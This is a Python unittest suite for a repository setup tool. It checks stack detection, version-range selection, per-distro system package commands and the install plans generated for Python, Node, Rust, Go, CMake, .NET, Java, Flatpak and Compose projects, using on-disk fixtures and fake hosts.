"""Stack detection, version requirements, system packages and the planner. Fixture trees on disk, fake hosts; nothing is executed."""
import os as _os, sys as _sys; [_sys.path.insert(0, _p) for _p in (_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))), _os.path.join(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))), "windows"), _os.path.join(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))), "voice")) if _p not in _sys.path]  # noqa: E402  winfix-r4:overlay-tests script mode `python tests\x.py` needs the repo on sys.path
import json
import tempfile
import unittest
from pathlib import Path

from repo_setup import detect, planner, sysdeps, versions
from repo_setup.host import Host, probe
from repo_setup.model import Plan, RepoRef, Stage, Tier, TrustReport


def tree(files: dict, name="demo") -> Path:
    root = Path(tempfile.mkdtemp()) / name
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text if isinstance(text, str) else json.dumps(text), encoding="utf-8")
    root.mkdir(parents=True, exist_ok=True)
    return root


def arch(tools=(), versions_=None, installed=(), **kw):
    base = {"git", "cc", "make", "python3", "pkg-config"}
    return Host(os="linux", distro="cachyos", family="arch", pkg="pacman", tools=base | set(tools),
                versions={"python3": "3.14.1", **(versions_ or {})}, installed=set(installed), **kw)


def debian(tools=(), **kw):
    return Host(os="linux", distro="ubuntu", family="debian", pkg="apt", tools={"git"} | set(tools), installed=set(), **kw)


def windows(tools=(), **kw):
    return Host(os="windows", pkg="winget", tools={"winget", "git"} | set(tools), installed=set(), **kw)


class S:  # settings stand-in
    projects_dir = Path(tempfile.gettempdir())
    auto_container_below_trust = 40
    prefer_route = ""


def make_plan(files, host=None, trust=60, name="demo", settings=None, **kw):
    root = tree(files, name)
    ref = RepoRef(owner="o", name=name, url=f"https://github.com/o/{name}")
    return planner.plan(ref, root, TrustReport(score=trust, level="medium"), settings or S(), host=host or arch({"uv", "node", "npm"}),
                        port_free=lambda p: True, free_bytes=lambda p: 10 ** 12, **kw)


def cmds(plan):
    return [s.command_text() for s in plan.steps]


class VersionTests(unittest.TestCase):
    def test_python_ranges(self):
        for spec, want in [(">=3.9,<3.13", "3.12"), ("^3.10", "3.12"), ("~=3.10", "3.12"), ("3.11", "3.11"), ("3.11.4", "3.11"),
                           (">=3.8,<3.12", "3.11"), ("<3.12", "3.11"), (">=3.13", "3.13"), ("==3.10.*", "3.10"), (">3.12.0,<3.12.2", "3.12")]:
            self.assertEqual(versions.pick_python(spec), want, spec)
        self.assertIsNone(versions.pick_python(""))
        with self.assertRaises(ValueError):
            versions.pick_python(">=3.30")

    def test_node_ranges(self):
        for spec, want in [("^18 || >=20", "22"), ("v20.11.0", "20"), ("lts/iron", "20"), ("18.x", "18"), ("~16.13", "16"), (">=18 <21", "20"),
                           ("<18", "16"), ("20.x || 22.x", "22")]:
            self.assertEqual(versions.pick_node(spec), want, spec)
        self.assertEqual(versions.pick_node("lts/*"), "lts")
        self.assertIsNone(versions.pick_node(""))

    def test_host_satisfies(self):
        self.assertTrue(versions.host_ok(">=3.9", "3.14.1", 2))
        self.assertFalse(versions.host_ok("<3.12", "3.12.4", 2))
        self.assertTrue(versions.host_ok("18", "18.20.1"))
        self.assertFalse(versions.host_ok("18", "20.1"))
        self.assertTrue(versions.host_ok("20.11.0", "20.18.0"))
        self.assertFalse(versions.host_ok(">=18", ""))

    def test_java_lts(self):
        self.assertEqual([versions.lts_java(n) for n in (8, 9, 11, 12, 17, 18, 21, 22)], [8, 11, 11, 17, 17, 21, 21, 25])


class DetectTests(unittest.TestCase):
    def hit(self, files, sid, **kw):
        d = detect.detect(tree(files), **kw)
        h = d.get(sid)
        self.assertIsNotNone(h, d.ids())
        return h

    def test_python_managers(self):
        self.assertEqual(self.hit({"uv.lock": "", "pyproject.toml": '[project]\nname="x"\nrequires-python=">=3.10"\n'}, "python").facts["manager"], "uv")
        self.assertEqual(self.hit({"poetry.lock": "", "pyproject.toml": '[tool.poetry]\nname="x"\n[tool.poetry.dependencies]\npython="^3.10"\nflask="*"\n'}, "python").facts["manager"], "poetry")
        self.assertEqual(self.hit({"Pipfile": '[packages]\nflask="*"\n[requires]\npython_version = "3.9"\n'}, "python").facts["spec"], "3.9")
        self.assertEqual(self.hit({"pdm.lock": "", "pyproject.toml": "[project]\nname='x'\n"}, "python").facts["manager"], "pdm")
        self.assertEqual(self.hit({"environment.yml": "name: x\ndependencies:\n  - python=3.10\n"}, "python").facts["manager"], "conda")
        self.assertEqual(self.hit({"requirements.txt": "flask\n"}, "python").facts["manager"], "pip")
        self.assertEqual(self.hit({"pyproject.toml": '[project]\nname="x"\ndependencies=["requests"]\n[build-system]\nrequires=["hatchling"]\n'}, "python").facts["manager"], "pip-project")

    def test_python_spec_sources(self):
        self.assertEqual(self.hit({"requirements.txt": "x", ".python-version": "3.11.4\n"}, "python").facts["spec"], "3.11.4")
        self.assertEqual(self.hit({"requirements.txt": "x", "runtime.txt": "python-3.10.9\n"}, "python").facts["spec"], "3.10.9")
        self.assertEqual(self.hit({"requirements.txt": "x", ".tool-versions": "nodejs 20.1.0\npython 3.12.1\n"}, "python").facts["spec"], "3.12.1")

    def test_python_entry_points(self):
        f = self.hit({"requirements.txt": "streamlit\n", "app.py": "import streamlit as st\n"}, "python").facts
        self.assertEqual((f["entry"]["type"], f["entry"]["port"]), ("streamlit", 8501))
        f = self.hit({"requirements.txt": "fastapi\nuvicorn\n", "main.py": "from fastapi import FastAPI\napi = FastAPI()\n"}, "python").facts
        self.assertEqual((f["entry"]["type"], f["entry"]["value"]), ("uvicorn", "main:api"))
        f = self.hit({"requirements.txt": "django\n", "manage.py": "#!/usr/bin/env python\n"}, "python").facts
        self.assertEqual(f["entry"]["type"], "django")
        f = self.hit({"pyproject.toml": '[project]\nname="x"\n[project.scripts]\nmytool="x:main"\n[build-system]\nrequires=["hatchling"]\n'}, "python").facts
        self.assertEqual((f["entry"]["type"], f["entry"]["value"]), ("script", "mytool"))
        f = self.hit({"requirements.txt": "gradio\n", "app.py": "import gradio as gr\ndemo.launch(server_port=7000)\n"}, "python").facts
        self.assertEqual(f["entry"]["port"], 7000)
        f = self.hit({"requirements.txt": "x\n", "pkg/__init__.py": "", "pkg/__main__.py": "print(1)\n"}, "python").facts
        self.assertEqual(f["entry"]["type"], "module")

    def test_python_gpu_and_native(self):
        f = self.hit({"requirements.txt": "torch==2.4.0\npsycopg2\n-r extra.txt\n", "extra.txt": "numpy\ntransformers\n"}, "python").facts
        self.assertTrue(f["torch"])
        self.assertIn("psycopg2", f["native_deps"])
        self.assertIn("transformers", f["deps"])
        self.assertTrue(self.hit({"requirements.txt": "torch==2.4.0+cu121\n"}, "python").facts["pinned_cuda"])

    def test_node_variants(self):
        f = self.hit({"package.json": {"name": "a", "scripts": {"dev": "vite", "build": "vite build"}, "devDependencies": {"vite": "^5"}},
                      "pnpm-lock.yaml": "", ".nvmrc": "v20.11.0\n"}, "node").facts
        self.assertEqual((f["manager"], f["spec"], f["entry"]["value"], f["entry"]["port"]), ("pnpm", "v20.11.0", "dev", 5173))
        f = self.hit({"package.json": {"scripts": {"start": "node server.js --port 4000"}, "dependencies": {"express": "4"}},
                      "package-lock.json": "{}"}, "node").facts
        self.assertEqual((f["manager"], f["entry"]["port"], f["lock"]), ("npm", 4000, True))
        f = self.hit({"package.json": {"packageManager": "yarn@4.1.0+sha256.abc", "scripts": {"start": "x"}}, "yarn.lock": ""}, "node").facts
        self.assertEqual((f["manager"], f["manager_version"], f["berry"]), ("yarn", "4.1.0", True))
        f = self.hit({"package.json": {"scripts": {"start": "bun run x.ts"}}, "bun.lockb": ""}, "node").facts
        self.assertEqual(f["manager"], "bun")
        f = self.hit({"package.json": {"scripts": {"start": "electron ."}, "devDependencies": {"electron": "30"}}}, "node").facts
        self.assertEqual((f["electron"], f["entry"]["kind"]), (True, "gui"))
        f = self.hit({"package.json": {"engines": {"node": ">=18 <21"}, "bin": {"mycli": "cli.js"}}}, "node").facts
        self.assertEqual((f["spec"], f["entry"]["type"]), (">=18 <21", "bin"))
        f = self.hit({"package.json": {"scripts": {"build": "next build", "start": "next start"}, "dependencies": {"next": "14"}}}, "node").facts
        self.assertTrue(f["entry"]["build"])

    def test_rust_go(self):
        f = self.hit({"Cargo.toml": '[package]\nname="tool"\n[dependencies]\nclap="4"\n', "src/main.rs": "fn main(){}", "rust-toolchain.toml": '[toolchain]\nchannel = "1.80.0"\n'}, "rust").facts
        self.assertEqual((f["bin"], f["channel"], f["cli"]), ("tool", "1.80.0", True))
        f = self.hit({"Cargo.toml": '[package]\nname="lib"\n'}, "rust").facts
        self.assertTrue(f["library_only"])
        f = self.hit({"Cargo.toml": '[workspace]\nmembers=["app","core"]\n', "app/Cargo.toml": '[package]\nname="app"\n', "app/src/main.rs": "", "core/Cargo.toml": '[package]\nname="core"\n'}, "rust").facts
        self.assertEqual(f["bins"], ["app"])
        f = self.hit({"go.mod": "module github.com/o/demo\n\ngo 1.22\ntoolchain go1.22.3\n", "main.go": 'package main\nimport "flag"\n'}, "go").facts
        self.assertEqual((f["version"], f["toolchain"], f["main"], f["cli"]), ("1.22", "1.22.3", ".", True))
        f = self.hit({"go.mod": "module x\ngo 1.21\n", "cmd/a/main.go": "package main\n", "cmd/demo/main.go": "package main\n"}, "go").facts
        self.assertEqual(f["main"], "cmd/demo")

    def test_containers(self):
        f = self.hit({"compose.yaml": 'services:\n  web:\n    build: .\n    ports:\n      - "8080:80"\n      - 127.0.0.1:9000:9000\n    environment:\n      K: ${API_KEY:?need}\n  db:\n    image: postgres\n'}, "compose").facts
        self.assertEqual((f["services"], f["ports"], f["has_build"], f["required_vars"]), (["web", "db"], [80, 9000], True, ["API_KEY"]))
        self.assertTrue(self.hit({"docker-compose.yml": "services:\n  a:\n    privileged: true\n"}, "compose").facts["privileged"])
        f = self.hit({"Dockerfile": "FROM node:22\nEXPOSE 3000\n"}, "dockerfile").facts
        self.assertEqual(f["ports"], [3000])

    def test_native_build_tools(self):
        f = self.hit({"CMakeLists.txt": "cmake_minimum_required(VERSION 3.14)\nproject(llama)\noption(GGML_CUDA \"x\" OFF)\noption(GGML_CUDA_FA_ALL_QUANTS \"x\" OFF)\nfind_package(OpenSSL)\nfind_package(Threads)\nadd_executable(llama-cli main.cpp)\n"}, "cmake").facts
        self.assertEqual((f["find_packages"], f["executables"], f["cuda_options"], f["project"]), (["openssl"], ["llama-cli"], ["GGML_CUDA"], "llama"))
        f = self.hit({"Makefile": "all: build\nbuild:\n\tcc x.c\n.PHONY: all\ninstall:\n\tcp a /usr/bin\n"}, "make").facts
        self.assertEqual(f["targets"], ["all", "build", "install"])
        f = self.hit({"meson.build": "project('demo', 'c')\nexecutable('demo', 'm.c')\ndependency('gtk+-3.0')\n"}, "meson").facts
        self.assertEqual(f["executables"], ["demo"])
        self.assertTrue(self.hit({"configure.ac": "AC_INIT([x],[1])", "autogen.sh": ""}, "autotools").facts["autogen"])
        self.assertEqual(self.hit({"justfile": "setup:\n  echo\nrun:\n  echo\n"}, "just").facts["targets"], ["setup", "run"])

    def test_dotnet_java_flatpak(self):
        f = self.hit({"App.sln": "", "src/App/App.csproj": '<Project Sdk="Microsoft.NET.Sdk.Web"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup></Project>',
                      "src/App/Properties/launchSettings.json": '{"profiles":{"x":{"applicationUrl":"http://localhost:5123"}}}'}, "dotnet").facts
        self.assertEqual((f["sdk_major"], f["launch"], f["web"], f["port"]), (8, "src/App/App.csproj", True, 5123))
        f = self.hit({"App.csproj": '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><OutputType>WinExe</OutputType><TargetFramework>net8.0-windows</TargetFramework><UseWPF>true</UseWPF></PropertyGroup></Project>'}, "dotnet").facts
        self.assertTrue(f["windows_only"])
        f = self.hit({"pom.xml": "<project><properties><maven.compiler.release>17</maven.compiler.release></properties><parent><artifactId>spring-boot-starter-parent</artifactId></parent></project>", "mvnw": ""}, "java").facts
        self.assertEqual((f["build"], f["version"], f["wrapper"], f["spring_boot"]), ("maven", 17, True, True))
        f = self.hit({"build.gradle.kts": "plugins { application }\njava { toolchain { languageVersion.set(JavaLanguageVersion.of(21)) } }\n", "gradlew": ""}, "java").facts
        self.assertEqual((f["build"], f["version"], f["application_plugin"]), ("gradle", 21, True))
        f = self.hit({"org.x.App.yml": "app-id: org.x.App\nruntime: org.gnome.Platform\nruntime-version: '46'\nmodules:\n  - name: a\n"}, "flatpak").facts
        self.assertEqual((f["app_id"], f["runtime"], f["runtime_version"]), ("org.x.App", "org.gnome.Platform", "46"))

    def test_monorepo_and_extras(self):
        d = detect.detect(tree({"backend/requirements.txt": "flask\n", "frontend/package.json": {"scripts": {"dev": "vite"}}, "node_modules/x/package.json": "{}"}))
        self.assertEqual({(s.id, s.root) for s in d.stacks}, {("python", "backend"), ("node", "frontend")})
        self.assertEqual(detect.detect(tree({"README.md": "x"})).notes, ["no known build manifest found"])
        self.assertTrue(detect.detect(tree({"pinokio.js": "x"})).has("pinokio"))
        self.assertTrue(detect.detect(tree({"Package.swift": "x"})).has("swift"))

    def test_env_keys(self):
        d = detect.detect(tree({"requirements.txt": "x", ".env.example": "# the key\nOPENAI_API_KEY=\nSECRET_KEY=changeme\nPORT=8080\nDEBUG=\n# FOO=bar\nDB_PASSWORD=your_password_here\nEMPTY=\n"}))
        by = {k.name: k for k in d.env_keys}
        self.assertEqual((by["OPENAI_API_KEY"].kind, by["OPENAI_API_KEY"].required), ("secret", True))
        self.assertEqual(by["SECRET_KEY"].kind, "generated")
        self.assertEqual((by["PORT"].kind, by["PORT"].example), ("default", "8080"))
        self.assertEqual(by["DEBUG"].kind, "ask")
        self.assertFalse(by["FOO"].required)
        self.assertEqual(by["DB_PASSWORD"].kind, "secret")
        self.assertNotIn("OPENAI", json.dumps([k.to_json() for k in d.env_keys]).replace("OPENAI_API_KEY", ""))


class SysdepsTests(unittest.TestCase):
    def test_per_distro_commands(self):
        st, warns, missing = sysdeps.system_steps(["toolchain", "cmake", "python-venv", "uv"], debian())
        self.assertEqual(len(st), 2)  # update and install are two plain commands: an admin step is never a shell line
        self.assertEqual(st[0].argv, ["apt-get", "update"])
        self.assertIsNone(st[1].shell)
        self.assertEqual(st[1].argv[:6], ["apt-get", "install", "-y", "build-essential", "cmake", "python3-venv"])
        self.assertIn("uv", missing)  # not packaged for debian
        st, _, _ = sysdeps.system_steps(["cmake", "jdk-21", "dotnet-8"], arch(installed=["cmake"]))
        self.assertEqual(st[0].argv, ["pacman", "-S", "--needed", "--noconfirm", "jdk21-openjdk", "dotnet-sdk-8.0"])
        self.assertTrue(st[0].needs_elevation and st[0].tier == Tier.SYSTEM)

    def test_skips_what_exists(self):
        self.assertEqual(sysdeps.system_steps(["git", "make", "cmake"], arch({"cmake"}))[0], [])
        st, _, _ = sysdeps.system_steps(["cmake"], arch(installed=["cmake"]))
        self.assertEqual(st, [])

    def test_windows_winget(self):
        st, _, _ = sysdeps.system_steps(["toolchain", "cmake", "openssl-dev", "tauri-libs"], windows())
        ids = [s.argv[3] for s in st]
        self.assertEqual(ids, ["Microsoft.VisualStudio.2022.BuildTools", "Kitware.CMake", "Microsoft.EdgeWebView2Runtime"])
        self.assertIn("--override", st[0].argv)
        self.assertTrue(all(s.argv[0] == "winget" and s.needs_elevation for s in st))

    def test_unknown_distro_reports_missing(self):
        st, warns, missing = sysdeps.system_steps(["cmake"], Host(os="linux", family="", pkg=""))
        self.assertEqual((st, missing), ([], ["cmake"]))
        self.assertTrue(warns)


class PlannerTests(unittest.TestCase):
    def assertWellFormed(self, plan):
        ids = [s.id for s in plan.steps]
        self.assertEqual(len(ids), len(set(ids)), ids)
        for s in plan.steps:
            self.assertTrue(s.argv or s.shell, s.id)
            self.assertNotIn("sudo", s.command_text())
        again = Plan.from_json(json.loads(json.dumps(plan.to_json())))
        self.assertEqual(again.sha256(), plan.sha256())
        self.assertEqual(json.loads(json.dumps(plan.to_card()))["plan_id"], plan.id)

    def test_python_uv_project(self):
        p = make_plan({"uv.lock": "", "pyproject.toml": '[project]\nname="demo"\nrequires-python=">=3.10,<3.13"\ndependencies=["flask"]\n[project.scripts]\ndemo="demo:main"\n'},
                      host=arch({"uv"}, {"python3": "3.14.1"}))
        self.assertEqual(p.stack, ["python"])
        self.assertEqual(cmds(p), ["uv python install 3.12", "uv sync --frozen --python 3.12"])
        self.assertEqual(p.launch.argv, [".venv/bin/demo"])
        self.assertEqual(p.launch.check.spec["argv"], [".venv/bin/demo", "--help"])
        self.assertEqual(p.tier, Tier.LOCAL)
        self.assertIn(".venv", p.uninstall_paths)
        self.assertWellFormed(p)

    def test_python_uses_host_python_when_it_fits(self):
        p = make_plan({"requirements.txt": "flask\n", "app.py": "from flask import Flask\napp = Flask(__name__)\n", ".python-version": "3.12\n"},
                      host=arch({"uv"}, {"python3": "3.12.4"}))
        self.assertEqual(cmds(p), ["uv venv --python 3.12 .venv", "uv pip install -r requirements.txt"])
        self.assertEqual(p.launch.port, 5000)
        self.assertEqual(p.launch.check.kind, "port")
        self.assertEqual(p.ports, [5000])

    def test_python_torch_gets_gpu_index_and_capped_python(self):
        p = make_plan({"requirements.txt": "torch\ntransformers\n", "main.py": "print(1)\n"}, host=arch({"uv", "nvidia-smi"}, gpu="nvidia", cuda="12.4"))
        self.assertIn("--extra-index-url https://download.pytorch.org/whl/cu124", cmds(p)[-1])
        self.assertIn("--python 3.12", cmds(p)[0] + " ".join(cmds(p)))
        self.assertGreater(p.est_download_mb, 2000)
        p = make_plan({"requirements.txt": "torch\n", "main.py": "print(1)\n"}, host=arch({"uv"}))
        self.assertIn("whl/cpu", cmds(p)[-1])
        p = make_plan({"requirements.txt": "torch\n", "main.py": "print(1)\n"}, host=windows({"uv", "python"}, gpu="nvidia", cuda="12.8"))
        self.assertIn("whl/cu128", " ".join(cmds(p)))

    def test_python_without_uv_arch_installs_package_debian_uses_local_copy(self):
        p = make_plan({"requirements.txt": "x\n", "main.py": "print(1)\n"}, host=arch(set()))
        self.assertEqual(p.steps[0].argv[:4], ["pacman", "-S", "--needed", "--noconfirm"])
        self.assertIn("uv", p.steps[0].argv)
        p = make_plan({"requirements.txt": "x\n", "main.py": "print(1)\n"}, host=debian({"python3"}))
        self.assertEqual(p.steps[0].argv, ["apt-get", "update"])
        self.assertIn("python3-venv", p.steps[1].argv)
        self.assertIn(".nimbus/uv/bin/uv", " ".join(cmds(p)))
        self.assertEqual(p.steps[1].stage, Stage.INSTALL)

    def test_python_poetry_conda_native(self):
        p = make_plan({"poetry.lock": "", "pyproject.toml": '[tool.poetry]\nname="x"\n[tool.poetry.dependencies]\npython="^3.10"\n'}, host=arch({"uv"}, {"python3": "3.12.1"}))
        self.assertEqual(cmds(p)[-1], "uv tool run --python 3.12 poetry install")
        self.assertEqual(p.steps[-1].env, {"POETRY_VIRTUALENVS_IN_PROJECT": "1"})
        p = make_plan({"environment.yml": "name: x\n"}, host=arch({"uv"}))
        self.assertEqual(p.steps, [])
        self.assertTrue(any("conda" in w for w in p.warnings))
        p = make_plan({"environment.yml": "name: x\n"}, host=arch({"uv", "micromamba"}))
        self.assertIn("micromamba env create", cmds(p)[0])
        p = make_plan({"requirements.txt": "psycopg2\n", "main.py": "x"}, host=debian({"uv", "python3"}))
        self.assertIn("libpq-dev", p.steps[1].argv)
        self.assertIn("python3-dev", p.steps[1].argv)

    def test_node_basic_and_pm_choice(self):
        p = make_plan({"package.json": {"scripts": {"dev": "vite"}, "devDependencies": {"vite": "5"}}, "package-lock.json": "{}"}, host=arch({"node", "npm"}))
        self.assertEqual(cmds(p), ["npm ci --no-audit --no-fund"])
        self.assertEqual((p.launch.argv, p.launch.port, p.launch.env), (["npm", "run", "dev"], 5173, {"BROWSER": "none"}))
        p = make_plan({"package.json": {"packageManager": "pnpm@9.1.0", "scripts": {"start": "node a.js"}}, "pnpm-lock.yaml": ""}, host=arch({"node", "npm", "corepack"}))
        self.assertEqual(cmds(p)[0], "corepack pnpm install --frozen-lockfile")
        p = make_plan({"package.json": {"scripts": {"start": "node a.js"}}, "bun.lock": ""}, host=arch({"node", "npm"}))
        self.assertEqual(cmds(p)[0], "npx --yes bun install --frozen-lockfile")
        p = make_plan({"package.json": {"scripts": {"start": "x"}}}, host=arch(set()))
        self.assertIn("nodejs", p.steps[0].argv)
        p = make_plan({"package.json": {"scripts": {"build": "next build", "start": "next start"}, "dependencies": {"next": "14"}}}, host=arch({"node", "npm"}))
        self.assertEqual([s.stage for s in p.steps], [Stage.INSTALL, Stage.BUILD])

    def test_node_version_routes(self):
        files = {"package.json": {"scripts": {"start": "node a.js"}, "engines": {"node": "^18"}}}
        p = make_plan(files, host=arch({"node", "npm"}, {"node": "22.1.0"}))
        self.assertIn("npm install --prefix .nimbus/node node@18 --no-audit --no-fund", cmds(p)[0])
        self.assertIn('"allowScripts":{"node":true}', cmds(p)[0])
        self.assertIn('PATH="$PWD/.nimbus/node/node_modules/.bin:$PATH" npm install', cmds(p)[1])
        self.assertEqual(p.launch.argv[:2], ["sh", "-c"])
        p = make_plan(files, host=arch({"node", "npm", "fnm"}, {"node": "22.1.0"}))
        self.assertEqual(cmds(p)[:2], ["fnm install 18", "fnm exec --using=18 npm install --no-audit --no-fund"])
        self.assertEqual(p.launch.argv[:3], ["fnm", "exec", "--using=18"])
        p = make_plan(files, host=arch({"node", "npm", "mise"}, {"node": "22.1.0"}))
        self.assertEqual(cmds(p)[0], "mise install node@18")
        p = make_plan(files, host=arch({"node", "npm"}, {"node": "18.19.0"}))
        self.assertEqual(cmds(p), ["npm install --no-audit --no-fund"])
        p = make_plan(files, host=windows({"node", "npm"}, versions={"node": "22.1.0"}))
        self.assertTrue(p.steps[1].shell.startswith('$env:PATH = "$PWD\\.nimbus\\node\\node_modules\\.bin;$env:PATH"; & '))

    def test_node_native_and_electron(self):
        bare = Host(os="linux", family="arch", pkg="pacman", tools={"node", "npm"}, installed=set())
        p = make_plan({"package.json": {"scripts": {"start": "x"}, "dependencies": {"node-sass": "9"}}}, host=bare)
        self.assertTrue({"python", "base-devel", "make"} <= set(p.steps[0].argv))
        p = make_plan({"package.json": {"scripts": {"start": "electron ."}, "devDependencies": {"electron": "30"}}}, host=arch({"node", "npm"}))
        self.assertIn("nss", p.steps[0].argv)
        self.assertEqual(p.launch.kind, "gui")
        self.assertTrue(any("sandbox" in w for w in p.warnings))

    def test_tauri(self):
        files = {"package.json": {"scripts": {"tauri": "tauri"}, "devDependencies": {"@tauri-apps/cli": "^2.0"}},
                 "src-tauri/Cargo.toml": '[package]\nname="myapp"\n', "src-tauri/src/main.rs": "fn main(){}", "package-lock.json": "{}"}
        p = make_plan(files, host=arch({"node", "npm"}))
        self.assertEqual(p.stack, ["node", "tauri"])
        self.assertIn("webkit2gtk-4.1", p.steps[0].argv)
        self.assertIn("rustup", p.steps[0].argv)
        self.assertIn("rustup default stable", cmds(p))
        self.assertIn("npm run tauri build -- --no-bundle", cmds(p))
        self.assertEqual(p.launch.argv, ["target/release/myapp"])
        self.assertEqual(p.launch.cwd, "src-tauri")
        p = make_plan(files, host=windows({"node", "npm"}))
        self.assertIn("Microsoft.EdgeWebView2Runtime", [s.argv[3] for s in p.steps if s.argv[0] == "winget"])
        self.assertWellFormed(p)

    def test_rust_go(self):
        p = make_plan({"Cargo.toml": '[package]\nname="demo"\n[dependencies]\nclap="4"\nopenssl="0.10"\n', "src/main.rs": "fn main(){}"}, host=arch(set()))
        self.assertEqual(cmds(p)[-2:], ["rustup default stable", "cargo build --release"])
        self.assertIn("openssl", p.steps[0].argv)
        self.assertEqual(p.launch.argv, ["target/release/demo"])
        self.assertEqual(p.launch.check.spec["argv"], ["target/release/demo", "--help"])
        self.assertEqual(p.steps[-1].timeout_s, 3600)
        p = make_plan({"Cargo.toml": '[package]\nname="demo"\n', "src/main.rs": "", "rust-toolchain.toml": '[toolchain]\nchannel="nightly"\n'}, host=arch({"cargo"}))
        self.assertEqual(cmds(p)[-2:], ["rustup default nightly", "cargo build --release"])
        p = make_plan({"Cargo.toml": '[package]\nname="demo"\n', "src/main.rs": ""}, host=arch({"cargo"}))
        self.assertEqual(cmds(p), ["cargo build --release"])
        p = make_plan({"Cargo.toml": '[package]\nname="lib"\n'}, host=arch({"cargo"}))
        self.assertTrue(any("library" in w for w in p.warnings))
        p = make_plan({"go.mod": "module x\ngo 1.22\n", "main.go": "package main\n"}, host=arch(set()), name="svc")
        self.assertEqual(cmds(p)[-1], "go build -o .nimbus/bin/svc .")
        self.assertIn("go", p.steps[0].argv)
        self.assertEqual(p.launch.argv, [".nimbus/bin/svc"])

    def test_cmake_with_cuda_and_libs(self):
        files = {"CMakeLists.txt": "project(llama)\noption(GGML_CUDA \"x\" OFF)\nfind_package(OpenSSL)\nfind_package(Weird)\nadd_executable(llama-cli m.cpp)\n"}
        p = make_plan(files, host=arch({"nvcc", "nvidia-smi", "cmake", "ninja"}, gpu="nvidia", cuda="12.6"))
        self.assertEqual(p.steps[0].argv[:5], ["pacman", "-S", "--needed", "--noconfirm", "openssl"])
        conf = next(s for s in p.steps if s.id == "cmake-configure")
        self.assertIn("-DGGML_CUDA=ON", conf.argv)
        self.assertIn("-G", conf.argv)
        self.assertEqual(p.launch.argv, ["build/bin/llama-cli"])
        self.assertTrue(any("weird" in w for w in p.warnings))
        p = make_plan(files, host=arch({"cmake", "ninja"}, gpu="nvidia"))
        self.assertTrue(any("CUDA toolkit" in w for w in p.warnings))
        self.assertNotIn("-DGGML_CUDA=ON", next(s for s in p.steps if s.id == "cmake-configure").argv)
        p = make_plan(files, host=windows({"cmake"}))
        conf = next(s for s in p.steps if s.id == "cmake-configure")
        self.assertNotIn("-G", conf.argv)
        self.assertEqual(p.launch.argv, ["cmd", "/c", "build\\bin\\Release\\llama-cli.exe"])
        self.assertIn("Microsoft.VisualStudio.2022.BuildTools", [s.argv[3] for s in p.steps if s.argv[0] == "winget"])

    def test_meson_autotools_make(self):
        p = make_plan({"meson.build": "project('demo', 'c')\nexecutable('demo','m.c')\ndependency('sdl2')\n"}, host=arch(set()))
        self.assertIn("meson", p.steps[0].argv)
        self.assertEqual(cmds(p)[-1], "meson compile -C build")
        p = make_plan({"configure.ac": "AC_INIT([x],[1])\n"}, host=arch(set()))
        self.assertIn("autoconf", p.steps[0].argv)
        self.assertTrue(any("--prefix" in c for c in cmds(p)))
        self.assertFalse(any(c.strip() == "make install" for c in cmds(p)))
        p = make_plan({"Makefile": "build:\n\tcc x.c\nrun:\n\t./a.out\ninstall:\n\tcp a /usr/bin\n"}, host=arch(set()))
        self.assertEqual(cmds(p)[-1], "make build")
        self.assertEqual(p.launch.argv, ["make", "run"])
        p = make_plan({"Makefile": "install:\n\tcp a /usr/bin\n"}, host=arch({"make"}))
        self.assertEqual(p.steps, [])
        self.assertTrue(any("install target" in w for w in p.warnings))

    def test_dotnet_java(self):
        files = {"App.sln": "", "src/App/App.csproj": '<Project Sdk="Microsoft.NET.Sdk.Web"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup></Project>'}
        p = make_plan(files, host=arch(set()))
        self.assertIn("dotnet-sdk-8.0", p.steps[0].argv)
        self.assertEqual(cmds(p)[1:], ["dotnet restore App.sln", "dotnet build -c Release --no-restore App.sln"])
        self.assertEqual(p.launch.argv[:3], ["dotnet", "run", "-c"])
        self.assertEqual(p.launch.port, 5000)
        p = make_plan({"App.csproj": '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><OutputType>WinExe</OutputType><TargetFramework>net8.0-windows</TargetFramework><UseWPF>true</UseWPF></PropertyGroup></Project>'}, host=arch(set()))
        self.assertFalse(p.platform_ok)
        self.assertTrue(any("Windows-only" in w for w in p.warnings))
        self.assertEqual(p.steps, [])
        p = make_plan({"pom.xml": "<project><java.version>17</java.version><x>spring-boot</x></project>", "mvnw": ""}, host=arch({"java", "javac"}, {"java": "21.0.1"}))
        self.assertEqual(cmds(p), ["sh mvnw -B -DskipTests package"])
        self.assertEqual(p.launch.argv, ["sh", "mvnw", "spring-boot:run"])
        self.assertEqual(p.launch.port, 8080)
        p = make_plan({"build.gradle": "plugins{id 'application'}\nsourceCompatibility = '21'\n", "gradlew": ""}, host=arch(set()))
        self.assertIn("jdk21-openjdk", p.steps[0].argv)
        self.assertEqual(p.launch.argv, ["sh", "gradlew", "run"])

    def test_flatpak_only_repo(self):
        p = make_plan({"org.x.App.yml": "app-id: org.x.App\nruntime: org.gnome.Platform\nruntime-version: '46'\nmodules:\n  - name: a\n"}, host=arch(set()))
        self.assertEqual(p.stack, ["flatpak"])
        self.assertTrue(any("flatpak-builder" in c for c in cmds(p)))
        self.assertEqual(p.launch.argv, ["flatpak", "run", "org.x.App"])
        self.assertTrue(all("--user" in s.argv for s in p.steps if s.argv[:2] == ["flatpak", "install"]))

    def test_compose_and_container_choice(self):
        files = {"compose.yaml": "services:\n  web:\n    build: .\n    ports:\n      - 8080:80\n", ".env.example": "API_KEY=\n"}
        p = make_plan(files, host=arch({"docker"}), name="web-app")
        self.assertEqual(p.tier, Tier.CONTAINER)
        self.assertEqual(cmds(p), ["docker compose -p nimbus-o-web-app -f compose.yaml build"])
        self.assertEqual((p.launch.kind, p.launch.port), ("compose", 80))
        self.assertIn("docker:project:nimbus-o-web-app", p.uninstall_paths)
        self.assertEqual([k.name for k in p.env_keys], ["API_KEY"])
        p = make_plan(files, host=arch(set()))
        self.assertIn("docker", p.steps[0].argv)
        self.assertEqual(p.steps[1].argv, ["systemctl", "start", "docker"])
        self.assertTrue(any("docker' group" in w for w in p.warnings))
        files2 = dict(files, **{"requirements.txt": "flask\n", "app.py": "x = 1\n"})
        p = make_plan(files2, host=arch({"docker", "uv"}), trust=70)
